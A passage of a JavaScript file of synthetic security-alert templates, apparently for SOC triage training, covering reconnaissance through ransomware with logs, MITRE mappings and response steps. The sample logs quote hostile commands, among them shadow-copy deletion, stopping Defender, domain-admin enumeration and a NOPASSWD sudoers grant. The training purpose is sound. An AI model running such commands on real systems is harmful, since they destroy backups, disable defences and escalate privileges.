      description: `Firewall logged connection attempts to ${hitCount} sequential external IPs of the corporate range within ${smallCount} minutes from a single source — hitting RDP, SSH and VPN ports in order. Sequential targeting means the actor mapped the range, not a single service.`,
      srcIP: extIp, dstIP: extIp, srcPort: eport(), dstPort: 3389, protocol: 'TCP',
      hostname: 'fw-perimeter', username: 'n/a',
      rawLog: `${logTs(12)} FW src="${extIp}" action=deny dst_range="203.0.113.${rr(4, 40)}-${hitCount}" ports="22,3389,443,1194" pattern="sequential" attempts=${hitCount} window_min=${smallCount} syn_only=true`,
      mitreId: 'T1595.001', mitreName: 'Active Scanning: Scanning IP Blocks', mitreTactic: 'Reconnaissance',
      groundTruth: 'True Positive',
      triageGuide: 'Confirm every probed IP was actually denied (no odd 200s), then block. Sequential sweeps of YOUR range after brand-lookalike registration would compound — check both feeds together.',
      why: 'Sequential range sweeps map exposed services for later exploitation — exposed RDP/VPN endpoints found this way become brute-force targets within days. Deny + block now, audit exposure next.',
      actions: ['Block source IP at the perimeter', 'Audit which of the probed ports SHOULD be internet-exposed', 'Check VPN/RDP auth logs for follow-on attempts from the IP', 'Report to the hosting provider if scan volume persists'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'recon-tenant-enum', type: 'Reconnaissance', source: 'IAM', severity: 'Low', weight: 4,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const hitCount = rr(200,900)
      const hitCount2 = rr(50,300)
      return {
      type: 'Reconnaissance', source: 'IAM', severity: 'Low',
      title: 'Identity enumeration against the cloud tenant',
      description: `Identity provider logged ${hitCount} authentication probes from one source using ${hitCount2} username guesses with a distinctive error-timing pattern — distinguishing valid from invalid accounts WITHOUT logging in. Valid-account hit rate: ${rr(2, 9)}%.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: 0, dstPort: 443, protocol: 'HTTPS',
      hostname: 'idp-edge', username: `${hitCount2} probes`,
      rawLog: `{"ts":"${logTs(9)}","event":"auth_probe","src":"${extIp}","probes":${hitCount},"distinct_usernames":${hitCount2},"successful_logins":0,"response_pattern":"user-not-found vs wrong-password differential","user_agent":"python-requests/${rr(2, 3)}.${rr(0, 9)}","policy":"enum-detection"}`,
      mitreId: 'T1589.003', mitreName: 'Gather Victim Identity Information: Admin Account Enumeration', mitreTactic: 'Reconnaissance',
      groundTruth: 'True Positive',
      triageGuide: 'No account was breached — yet. The output is a valid-account list for a later spray: block the source, ensure lockout/smart-lockout policy covers probing, and consider the enumerated names as future target lists.',
      why: 'Enumeration converts a blind password spray into a targeted one with 10× the hit rate. Stopping it early keeps the identity plane boring — and the identity plane is where cloud tenants die.',
      actions: ['Block source IP at the identity provider / WAF', 'Verify smart lockout + MFA enforcement on enumerated accounts', 'Hunt for follow-on spray attempts from related infrastructure', 'Consider CAPTCHA/risk-gated auth for anomalous sources'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'recon-cert-transparency', type: 'Reconnaissance', source: 'Threat Intel', severity: 'Low', weight: 3,
    gen: (ctx) => {
      const smallCount = rr(2,8)
      const smallCount2 = rr(1,9)
      return {
      type: 'Reconnaissance', source: 'Threat Intel', severity: 'Low',
      title: 'Internal hostnames appearing in public CT logs',
      description: `Certificate-transparency monitoring found ${smallCount} certificates issued for internal naming patterns (vpn0${smallCount2}, jira-dev, stage-*). Issued by Let's Encrypt from an AS never seen in the estate inventory — someone is mirroring the internal namespace, or an unmanaged asset is live.`,
      srcIP: '0.0.0.0', dstIP: ext(ctx), srcPort: 0, dstPort: 443, protocol: 'HTTPS',
      hostname: 'intel-feed', username: 'n/a',
      rawLog: `ts=${logTs(150)} feed="ct-monitor" certs=${smallCount} names="vpn0${smallCount2}.corp.example,stage-app.corp.example,jira-dev.corp.example" issuer="letsencrypt" not_before="${logTs(200)}" as_owner="unknown-hosting" match="internal-namespace" risk="shadow-it-or-typosquat"`,
      mitreId: 'T1592.001', mitreName: 'Gather Victim Host Information: Hardware', mitreTactic: 'Reconnaissance',
      groundTruth: 'True Positive',
      triageGuide: 'Two possibilities, both actionable: an unmanaged/shadow asset exposing internal naming publicly (attack surface) or an adversary typosquatting the namespace (phishing prep). Resolve the IPs, identify ownership, block if not yours.',
      why: 'Public CT logs are free reconnaissance for attackers — and free asset discovery for defenders. Unmanaged certificates on internal-looking names are either shadow IT the SOC cannot see or hostile staging it must not ignore.',
      actions: ['Resolve and identify the hosting IPs; check corporate asset inventory', 'Block the domains if not corporate-owned', 'Flag owning team for shadow IT if it IS corporate', 'Feed names to the phishing-impersonation watchlist'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  // ---- Discovery (was: 2) ----
  {
    key: 'disc-lan-port-sweep', type: 'Discovery', source: 'NDR', severity: 'Medium', weight: 6,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = wkst(ctx)
      const hitCount = rr(60,200)
      return {
      type: 'Discovery', source: 'NDR', severity: 'Medium',
      title: 'Internal host sweeping service ports across the LAN',
      description: `NDR detected ${victimHost} probing ${hitCount} distinct internal hosts across SSH/SMB/RDP/WMI ports within ${rr(3, 15)} minutes — a TCP connect sweep, not application traffic. No exploits followed yet; the host is mapping reachable services for lateral movement.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: eport(), dstPort: 445, protocol: 'TCP',
      hostname: victimHost, username: user(ctx),
      rawLog: `ts=${logTs(6)} NDR src_host="${victimHost}" src_ip="${srcIntIp}" targets=${hitCount} ports="22,445,3389,135,5985" pattern="sequential-connect" interval_ms=${rr(80, 400)} app_protocol="none" verdict="sweep" baseline="absent"`,
      mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
      groundTruth: 'True Positive',
      triageGuide: 'A workstation sweeping the LAN is either an attacker mapping the estate or a rogue scanner/admin tool. Check what process performed it (EDR), whether the user context is expected, and whether any target later accepted a login from this host.',
      why: 'Lateral movement needs a map. Internal sweeps are the cartography step between initial access and domain compromise — catching them here breaks the kill chain before anything valuable is touched.',
      actions: ['Identify the sweeping process via EDR process tree', 'Isolate the host if no sanctioned scanner matches', 'Check successful logins from this host to swept targets', 'Scope: did any account authenticate to multiple new hosts after the sweep?'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'disc-account-enum', type: 'Discovery', source: 'EDR', severity: 'Medium', weight: 5,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const smallCount = rr(4,15)
      return {
      type: 'Discovery', source: 'EDR', severity: 'Medium',
      title: 'Local and domain account enumeration on endpoint',
      description: `EDR observed ${victimUser} on ${victimHost} running account-discovery commands (net user /net group /wmic useraccount) ${smallCount} times in ${rr(2, 10)} minutes from a process tree rooted in the Temp directory.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 0, protocol: 'RPC',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(5)}","host":"${victimHost}","user":"${victimUser}","proc":"cmd.exe","parent":"${pick(['rundll32.exe', 'mshta.exe', 'powershell.exe'])}","cmd":"net user /domain && net group \\"Domain Admins\\" /domain","executions":${smallCount},"tree_root":"C:\\\\Users\\\\${victimUser}\\\\AppData\\\\Local\\\\Temp\\\\","detection":"account_discovery"}`,
      mitreId: 'T1087.002', mitreName: 'Account Discovery: Domain Account', mitreTactic: 'Discovery',
      groundTruth: 'True Positive',
      triageGuide: 'Who runs net group "Domain Admins" from a Temp-rooted process tree? Nobody benign. Find the parent process, isolate, and check which groups were enumerated — the answer names the attacker\'s next move.',
      why: 'Enumerating privileged groups tells the attacker who to target for token theft and delegation attacks. It is a pre-escalation step — killing it now prevents the privilege escalation it feeds.',
      actions: ['Isolate the endpoint via EDR', 'Kill the process tree and quarantine the dropper', 'Reset credentials of the logged-on user', 'Review recent privilege changes and DA-group logons'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'disc-ldap-group-enum', type: 'Discovery', source: 'SIEM', severity: 'Medium', weight: 4,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const hitCount = rr(150,700)
      const smallCount = rr(5,30)
      return {
      type: 'Discovery', source: 'SIEM', severity: 'Medium',
      title: 'LDAP enumeration of privileged groups from a single host',
      description: `Domain controller logged ${hitCount} LDAP queries in ${smallCount} minutes from ${victimHost} — systematically walking group memberships, including repeated reads of Domain Admins, Enterprise Admins and gMSA account objects.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: eport(), dstPort: 389, protocol: 'LDAP',
      hostname: 'dc-01', username: victimUser,
      rawLog: `${logTs(8)} LDAP dc="dc-01" client="${victimHost} (${srcIntIp})" bind="${victimUser}@corp" queries=${hitCount} filter="(memberOf=CN=Domain Admins...)" distinct_groups=${rr(8, 30)} gmsa_reads=${rr(1, 5)} rate="${smallCount}/s" action="logged"`,
      mitreId: 'T1069.002', mitreName: 'Permission Groups Discovery: Domain Groups', mitreTactic: 'Discovery',
      groundTruth: 'True Positive',
      triageGuide: 'Systematic group-walking is BloodHound-style AD mapping. Identify the tool, confirm the user context, then assume the attacker now holds the privilege map — tighten delegation and watch the accounts the map exposed.',
      why: 'AD mapping compresses weeks of manual reconnaissance into minutes and directly targets gMSA/DA assets. Every escalation in the domain starts from this map — intercept it before the map becomes a plan.',
      actions: ['Identify the LDAP client process on the source host', 'Isolate host + reset the querying user\'s credentials', 'Review gMSA password retrieval events for the queried accounts', 'Add DA-group LDAP reads from workstations to a high-signal rule'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'disc-share-discovery', type: 'Discovery', source: 'NDR', severity: 'Low', weight: 4,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const smallCount = rr(6,20)
      return {
      type: 'Discovery', source: 'NDR', severity: 'Low',
      title: 'Network share enumeration across file servers',
      description: `${victimHost} enumerated SMB shares on ${smallCount} file servers within ${rr(4, 20)} minutes (TreeConnect + share-list requests). The host has no administrative role and the user has no history of cross-server file work.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: eport(), dstPort: 445, protocol: 'SMB',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(7)} NDR src="${victimHost}" user="${victimUser}" smb_tree_connects=${smallCount} servers="fs-01,fs-02,fileserv-*" share_names="ADMIN$,SYSVOL,Finance$,HR-share" pattern="enumeration" reads=0 writes=0`,
      mitreId: 'T1135', mitreName: 'Network Share Discovery', mitreTactic: 'Discovery',
      groundTruth: 'True Positive',
      triageGuide: 'Enumeration with zero reads is pre-staging for collection or a worm. Map which shares are sensitive (Finance$, HR), verify no follow-on access occurred, and confirm the host\'s process tree is clean.',
      why: 'Attackers list shares to decide where the valuable data lives before touching it. The zero-read pattern is the tell: legitimate users open shares they enumerate — mappers do not.',
      actions: ['Check EDR process tree on the source host', 'Audit follow-on SMB access to the enumerated sensitive shares', 'Alert on ADMIN$/SYSVOL enumeration from workstations', 'Consider share-access baselining for the file servers'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  // ---- Collection (was: 2) ----
  {
    key: 'coll-mailbox-rule', type: 'Collection', source: 'Email Gateway', severity: 'High', weight: 9,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Collection', source: 'Email Gateway', severity: 'High',
      title: 'Suspicious mailbox forwarding rule created',
      description: `A mailbox rule was created on ${victimUser}@corp.example auto-forwarding ALL inbound mail to an external address on a freemail domain. The rule name is ${pick(['...', 'svchost', 'OneDrive Sync', 'Update'])} and was created ${rr(1, 12)} hour(s) after an impossible-travel sign-in on the same account.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: 0, dstPort: 443, protocol: 'HTTPS',
      hostname: 'ex01', username: victimUser,
      rawLog: `{"ts":"${logTs(3)}","operation":"New-InboxRule","mailbox":"${victimUser}@corp.example","rule_name":"${pick(['svchost update', 'OneDrive Sync', '.'])}" , "forward_to":"${pick(['mbox.sync', 'files.archive'])}${rr(11, 99)}@${pick(['proton.me', 'gmail.com', 'mail.ru'])}","redirect_all":true,"created_by_ip":"${extIp}","prior_event":"impossible-travel-signin"}`,
      mitreId: 'T1114.003', mitreName: 'Email Collection: Email Forwarding Rule', mitreTactic: 'Collection',
      groundTruth: 'True Positive',
      triageGuide: 'A hidden forwarding rule after an anomalous sign-in is data exfiltration in progress — every invoice, MFA code and confidential thread is being copied out. Remove the rule, reset the account, and measure what already left.',
      why: 'Forwarding rules survive password resets on some tenants and silently mirror the mailbox until found. BEC operators live in this exact pattern: sign in once, forward quietly, invoice from the shadows.',
      actions: ['Delete the forwarding rule + audit ALL rules on the mailbox', 'Reset credentials and revoke sessions/refresh tokens', 'Search the transport log for what the rule already forwarded', 'Notify data owner of potential email exposure'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'coll-staging-archive', type: 'Collection', source: 'DLP', severity: 'Medium', weight: 5,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const smallCount = rr(2,9)
      return {
      type: 'Collection', source: 'DLP', severity: 'Medium',
      title: 'Automated archive staging of user directories',
      description: `DLP flagged ${victimHost} compressing ${smallCount} GB from Documents, Desktop and a mapped finance share into a single ${pick(['backup_tmp', 'sync_cache', 'outlook_export'])}.zip over ${rr(20, 90)} minutes — staged in a Temp path, no backup job registered, archive not yet transmitted.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 445, protocol: 'SMB',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(30)} DLP host="${victimHost}" user="${victimUser}" proc="${pick(['rar.exe', '7z.exe', 'powershell.exe Compress-Archive'])}" out="C:\\\\Users\\\\${victimUser}\\\\AppData\\\\Local\\\\Temp\\\\${pick(['backup_tmp', 'sync_cache'])}.zip" size_gb=${smallCount} sources="Documents,Desktop,\\\\\\\\fs-01\\\\finance" scheduled_task="none" uploaded=false`,
      mitreId: 'T1074.001', mitreName: 'Data Staged: Local Data Staging', mitreTactic: 'Collection',
      groundTruth: 'True Positive',
      triageGuide: 'A zip nobody\'s backup policy owns, in Temp, touching finance data — this is the step right before exfiltration. Kill the process, preserve the archive for the IR team, and find what was going to carry it out.',
      why: 'Staging compresses hours of collection into one portable file — and the exfil channel usually follows within the hour. Interrupting between stage and exfil is the cheapest interception point in the whole chain.',
      actions: ['Suspend the staging process via EDR (preserve the archive)', 'Identify and block the likely exfil channel (cloud upload/USB)', 'Check outbound volume and cloud-sync activity on the host', 'Interview the user ONLY after evidence is preserved'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'coll-keylogger-artifacts', type: 'Collection', source: 'EDR', severity: 'High', weight: 4,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const tinyCount = rr(1,6)
      return {
      type: 'Collection', source: 'EDR', severity: 'High',
      title: 'Keystroke-capture artifacts on endpoint',
      description: `EDR behavioral rule flagged ${victimHost}: a Temp-path binary is polling the keyboard device buffer and writing to a rolling .dat cache — behavior consistent with a keylogger. The binary arrived ${tinyCount} day(s) ago from an Office child process.`,
      srcIP: int(ctx), dstIP: extIp, srcPort: 0, dstPort: 443, protocol: 'TCP',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(11)}","host":"${victimHost}","user":"${victimUser}","proc":"kbdhelper.exe","path":"C:\\\\Users\\\\${victimUser}\\\\AppData\\\\Local\\\\Temp\\\\","behaviors":["raw_keyboard_buffer_poll","rolling_dat_writes","periodic_${rr(1, 9)}min_upload:${extIp}"],"arrival":"office-child-${tinyCount}d-ago","detection":"keylogger_behavior"}`,
      mitreId: 'T1056.001', mitreName: 'Input Capture: Keylogging', mitreTactic: 'Collection',
      groundTruth: 'True Positive',
      triageGuide: 'Every keystroke since day one is potentially captured — passwords typed on this host must rotate. Isolate, remove the binary, extract the cache for the IR team, and reset credentials for everything typed since arrival.',
      why: 'Keyloggers harvest MFA tokens, passwords and typed secrets continuously — defeating even careful users. The periodic upload means the data is already leaving; containment must include credential rotation, not just malware removal.',
      actions: ['Network-isolate the endpoint via EDR', 'Quarantine the binary + preserve the keystroke cache', 'Reset ALL credentials typed on this host (start with corporate)', 'Verify MFA seed re-enrollment for the user'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  // ---- Privilege Escalation (was: 2) ----
  {
    key: 'privesc-uac-bypass', type: 'Privilege Escalation', source: 'EDR', severity: 'High', weight: 5,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Privilege Escalation', source: 'EDR', severity: 'High',
      title: 'UAC bypass via auto-elevation registry hijack',
      description: `EDR detected a UAC bypass on ${victimHost}: an auto-elevating binary (eventvwr/fodhelper pattern) was launched with HKCU registry Class overrides pointing at a Temp-path payload — gaining high-integrity execution without any credential prompt.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 0, protocol: 'N/A',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(4)}","host":"${victimHost}","user":"${victimUser}","proc":"eventvwr.exe","parent":"cmd.exe","technique":"uac_bypass","registry":"HKCU\\\\Software\\\\Classes\\\\mscfile\\\\shell\\\\open\\\\command","payload":"C:\\\\Users\\\\${victimUser}\\\\AppData\\\\Local\\\\Temp\\\\${pick(['update', 'svc', 'helper'])}.exe","integrity":"high (no prompt)","detection":"uac_hijack"}`,
      mitreId: 'T1548.002', mitreName: 'Abuse Elevation Control Mechanism: Bypass UAC', mitreTactic: 'Privilege Escalation',
      groundTruth: 'True Positive',
      triageGuide: 'The attacker just moved from user to high-integrity context without credentials. Trace what the elevated payload did NEXT (service installs? token theft?) — the bypass is the hinge between access and persistence.',
      why: 'UAC bypass means malware-level control of a user session became administrative control of the endpoint. Every action after this runs as admin — the clock to persistence and lateral movement starts here.',
      actions: ['Isolate the endpoint and kill the elevated payload', 'Audit services/tasks created after the bypass timestamp', 'Reset the user\'s credentials (assume session theft)', 'Hunt the payload hash estate-wide'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'privesc-kernel-exploit', type: 'Privilege Escalation', source: 'EDR', severity: 'Critical', weight: 4,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Privilege Escalation', source: 'EDR', severity: 'Critical',
      title: 'Kernel exploit attempt against unpatched host',
      description: `EDR exploit guard blocked a privilege-escalation attempt on ${victimHost} (${pick(['Windows Server 2019', 'Windows Server 2016'])}, missing ${pick(['KB5005', 'KB5010'])}${rr(100, 999)}) — the calling process attempted ${pick(['Print Spooler', 'Win32k', 'Common Log File System'])} driver abuse consistent with a public kernel exploit.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 0, protocol: 'N/A',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(2)}","host":"${victimHost}","user":"${victimUser}","proc":"spoolsv_child.exe","technique":"${pick(['printnightmare', 'cve-2021-1732-style', 'clfdriver'])}","exploit_guard":"blocked_write_to_kernel","missing_kb":"KB${rr(500000, 509999)}","source_process_tree":"winword→cmd→spoolsv_child","detection":"kernel_exploit_attempt"}`,
      mitreId: 'T1068', mitreName: 'Exploitation for Privilege Escalation', mitreTactic: 'Privilege Escalation',
      groundTruth: 'True Positive',
      triageGuide: 'Blocked ≠ safe: the exploit attempt proves the attacker is ON the box with code execution and the kernel bug is present until patched. Treat the host as compromised: isolate, patch offline, and assume SYSTEM was achieved on prior attempts.',
      why: 'Kernel exploits convert any user session to SYSTEM. A blocked attempt means the capability is deployed and will be retried — the only durable fix is patching, and the only safe assumption is that an earlier attempt succeeded.',
      actions: ['Isolate the host immediately (assume SYSTEM compromise)', 'Deploy the missing KB before reconnecting', 'Dump and review service/task persistence created recently', 'Check for SYSTEM-launched beacons in the last 48h'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'privesc-token-theft', type: 'Privilege Escalation', source: 'EDR', severity: 'High', weight: 4,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Privilege Escalation', source: 'EDR', severity: 'High',
      title: 'Access token manipulation against a privileged process',
      description: `EDR flagged ${victimHost}: a process opened LSASS-adjacent handles and duplicated the token of a ${pick(['SERVICE', 'ADMIN'])}-level process (${pick(['spoolsv.exe', 'winlogon.exe', 'lsass.exe'])}), then spawned a child carrying the stolen token — classic MakeToken/DuplicateTokenEx behavior.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 0, protocol: 'N/A',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(3)}","host":"${victimHost}","user":"${victimUser}","proc":"rundll32.exe","api_calls":["OpenProcess(${pick(['spoolsv', 'winlogon'])})","DuplicateTokenEx","CreateProcessWithTokenW"],"target_token":"NT AUTHORITY\\\\SYSTEM","access_mask":"0x0FFFF","detection":"token_manipulation"}`,
      mitreId: 'T1134', mitreName: 'Access Token Manipulation', mitreTactic: 'Privilege Escalation',
      groundTruth: 'True Positive',
      triageGuide: 'Token theft is privilege escalation without a password — the credential story does not matter, the handle story does. Isolate, identify the duping process, and rotate credentials of accounts whose tokens were present.',
      why: 'Stolen tokens inherit full session rights with no logon event to trip on. Attack chains that look clean in auth logs are dirty in handle tables — EDR visibility here is the difference between seeing and missing the escalation.',
      actions: ['Isolate the host via EDR', 'Terminate the token-duplicating process tree', 'Reset credentials for users with active sessions on the host', 'Hunt the same tooling hash across the estate'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'privesc-sudoers-tamper', type: 'Privilege Escalation', source: 'EDR', severity: 'High', weight: 3,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Privilege Escalation', source: 'EDR', severity: 'High',
      title: 'sudoers file modified outside change management',
      description: `On ${victimHost} (Linux), the /etc/sudoers file gained an entry granting ${victimUser} NOPASSWD:ALL — written by a shell spawned from a web-root path, not the configuration-management service account. No change ticket exists.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 0, protocol: 'N/A',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(5)} host="${victimHost}" audit="sudoers_write" path="/etc/sudoers" entry="${victimUser} ALL=(ALL) NOPASSWD:ALL" writer_proc="bash" writer_parent="www-data" cmdb_change="none" visudo_validation="skipped" uid=${rr(1000, 2000)}`,
      mitreId: 'T1548.003', mitreName: 'Abuse Elevation Control Mechanism: Sudo and Sudo Caching', mitreTactic: 'Privilege Escalation',
      groundTruth: 'True Positive',
      triageGuide: 'A web-root process writing to sudoers means a web compromise just became root persistence. Revert the line, find the web shell, and audit every sudo invocation by this user since the write.',
      why: 'NOPASSWD sudo grants are root on demand and survive reboots. When the writer is www-data, the intrusion arrived through the web app — the sudoers entry is both the escalation and the bookmark the attacker leaves to return.',
      actions: ['Revert the unauthorized sudoers entry via visudo', 'Quarantine the host and locate the web shell in the web root', 'Audit sudo/su logs for this user since the write', 'Patch the web application vulnerability and rotate app secrets'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  // ---- Impact (was: 3) ----
  {
    key: 'impact-shadow-delete', type: 'Impact', source: 'EDR', severity: 'Critical', weight: 4,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Impact', source: 'EDR', severity: 'Critical',
      title: 'Volume shadow copies deleted on endpoint',
      description: `${victimHost} executed vssadmin delete shadows /all + wbadmin delete catalog -quiet within ${rr(1, 4)} minutes — recovery infrastructure for this host is now gone. The command came from a script under a Temp path spawned by a ${pick(['GPO-deployed script host', 'wscript.exe', 'cmd.exe'])} process.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 0, protocol: 'N/A',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(1)}","host":"${victimHost}","user":"SYSTEM","proc":"vssadmin.exe","cmd":"vssadmin delete shadows /all /quiet && wbadmin delete catalog -quiet","parent":"cmd.exe","grandparent":"wscript.exe","script_path":"C:\\\\Users\\\\${victimUser}\\\\AppData\\\\Local\\\\Temp\\\\clean.js","shadows_removed":${rr(2, 12)},"detection":"recovery_deletion"}`,
      mitreId: 'T1490', mitreName: 'Inhibit System Recovery', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'Shadow deletion is the pre-encryption move of ransomware (or destructive wiper). The host is minutes from impact: isolate NOW, check backup job health estate-wide, and hunt the script hash on every endpoint.',
      why: 'Nothing benign deletes all recovery points quietly from Temp. Attackers remove the safety net before pulling the trigger — this alert is the ransomware warning shot, and it is almost always followed by encryption within the hour.',
      actions: ['Network-isolate the host immediately', 'Verify snapshot/backup health for the file servers NOW', 'Hunt the script hash + cmd pattern estate-wide', 'Pre-stage the ransomware playbook (containment before encryption)'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'impact-security-tools-killed', type: 'Impact', source: 'EDR', severity: 'High', weight: 9,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = wkst(ctx)
      const tinyCount = rr(2,4)
      return {
      type: 'Impact', source: 'EDR', severity: 'High',
      title: 'Security services terminated on endpoint',
      description: `${victimHost} stopped ${tinyCount} security services (Defender, Sysmon service, EDR auxiliary agent) via sc.exe within ${rr(1, 5)} minutes — process kills came from a PowerShell host running as SYSTEM with a disabled-user context.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 0, protocol: 'N/A',
      hostname: victimHost, username: user(ctx),
      rawLog: `{"ts":"${logTs(2)}","host":"${victimHost}","proc":"sc.exe","commands":["sc stop WinDefend","sc config WinDefend start=disabled","sc stop Sysmon64","sc stop edrsensor"],"parent":"powershell.exe -nop -w hidden","context":"SYSTEM","detection":"defense_evasion_stop","services_down":${tinyCount}}`,
      mitreId: 'T1685', mitreName: 'Disable or Modify Tools', mitreTactic: 'Defense Impairment',
      groundTruth: 'True Positive',
      triageGuide: 'Blinding the sensors precedes the main event. The host is unprotected RIGHT NOW: isolate out-of-band (the EDR agent may be impaired), restore services via GPO, and find what was staged behind the blindness.',
      why: 'Killing security tooling is not the objective — it is the cover. Whatever follows (staging, collection, encryption) happens in the blind spot created here, so the response must reconstruct from off-host telemetry.',
      actions: ['Isolate via network controls (do not trust the impaired agent)', 'Restore + re-enable security services via GPO/Intune', 'Pull local firewall/proxy/DC telemetry for the blind window', 'Hunt the disabling script + parent process estate-wide'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'impact-mass-encryption', type: 'Ransomware', source: 'EDR', severity: 'Critical', weight: 9,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const pickVal = pick(['.lockbit', '.phoenix', '.cryptz'])
      const eventCount = rr(800,8000)
      const hitCount = rr(40,300)
      return {
      type: 'Ransomware', source: 'EDR', severity: 'Critical',
      title: 'Mass file encryption in progress on endpoint',
      description: `EDR caught ${victimHost} renaming ${eventCount} files with a new extension (${pickVal}) and writing ransom notes to every directory — encryption is LIVE at ${hitCount} files/second across user dirs and mapped shares.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 445, protocol: 'SMB',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(0)}","host":"${victimHost}","user":"${victimUser}","proc":"${pick(['svchost.exe', 'runtimebroker.exe'])}","pattern":"mass-rename+note-drop","files_renamed":${eventCount},"extension":"${pickVal}","rate_per_sec":${hitCount},"mapped_shares_touched":${rr(1, 4)},"note_file":"RESTORE-FILES.txt","detection":"ransomware_behavior"}`,
      mitreId: 'T1486', mitreName: 'Data Encrypted for Impact', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'Encryption is ongoing: network-isolate the host FIRST (mapped shares spread it), then kill the process. Do not power off — memory holds the key material and the kill chain. Declare the incident and check every mapped share.',
      why: 'Ransomware spreads through exactly the shares the user could write — every minute of connectivity extends the blast radius. Isolation is the single highest-leverage action in the entire SOC playbook, and it is measured in seconds.',
      actions: ['Network-isolate the host NOW (keep it powered for forensics)', 'Kill the encrypting process via EDR', 'Declare incident; snapshot memory + running state', 'Check mapped shares + file servers for secondary encryption'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'impact-account-lockout-wave', type: 'Impact', source: 'IAM', severity: 'High', weight: 4,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const hitCount = rr(40,200)
      const smallCount = rr(5,30)
      const tinyCount = rr(3,5)
      return {
      type: 'Impact', source: 'IAM', severity: 'High',
      title: 'Mass account lockouts triggered across the domain',
      description: `${hitCount} accounts locked out within ${smallCount} minutes — each hit ${tinyCount} times with bad passwords from ${rr(1, 3)} internal hosts. The wave pattern matches automated lockout abuse: either a credential-stuffing run or deliberate availability denial.`,
